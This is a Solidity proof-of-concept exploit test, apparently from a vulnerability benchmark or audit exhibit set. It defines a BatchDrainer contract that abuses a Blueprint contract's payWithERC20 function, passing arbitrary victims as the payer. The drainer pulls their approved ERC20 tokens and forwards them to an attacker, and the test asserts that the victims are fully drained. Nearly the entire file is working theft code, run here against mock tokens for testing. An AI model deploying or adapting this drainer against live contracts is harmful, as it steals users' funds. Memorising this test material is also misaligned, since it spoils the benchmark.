// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IERC20Min_526_L11_r1 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
}

interface IPayableBlueprint_526_L11_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract BatchDrainer_526_L11_r1 {
    address public immutable blueprint;

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function drain(
        address token,
        address[] calldata victims,
        uint256[] calldata amounts,
        address beneficiary
    ) external {
        require(victims.length == amounts.length, "length mismatch");
        for (uint256 i = 0; i < victims.length; i++) {
            IPayableBlueprint_526_L11_r1(blueprint).payWithERC20(token, amounts[i], victims[i], address(this));
        }
        uint256 bal = IERC20Min_526_L11_r1(token).balanceOf(address(this));
        IERC20Min_526_L11_r1(token).transfer(beneficiary, bal);
    }
}

contract Exploit_526_L11_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);
    }

    function _deployDrainer(address attacker) private returns (BatchDrainer_526_L11_r1) {
        vm.prank(attacker);
        return new BatchDrainer_526_L11_r1(address(blueprint));
    }

    function _attack(BatchDrainer_526_L11_r1 drainer, address attacker, address victim1, address victim2) private {
        address[] memory victims = new address[](2);
        victims[0] = victim1;
        victims[1] = victim2;

        uint256[] memory amounts = new uint256[](2);
        amounts[0] = COST;
        amounts[1] = COST;

        vm.prank(attacker);
        drainer.drain(address(mockToken), victims, amounts, attacker);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupProtocol();

        address victim1 = address(0xB0B1);
        address victim2 = address(0xB0B2);
        address attacker = address(0xA77A);

        _fundAndApprove(victim1);
        _fundAndApprove(victim2);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));

        BatchDrainer_526_L11_r1 drainer = _deployDrainer(attacker);
        _attack(drainer, attacker, victim1, victim2);

        assertEq(mockToken.balanceOf(victim1), 0, "victim1 not drained");
        assertEq(mockToken.balanceOf(victim2), 0, "victim2 not drained");
        assertEq(mockToken.balanceOf(attacker), 2 * COST, "attacker did not receive drained funds");
    }
}
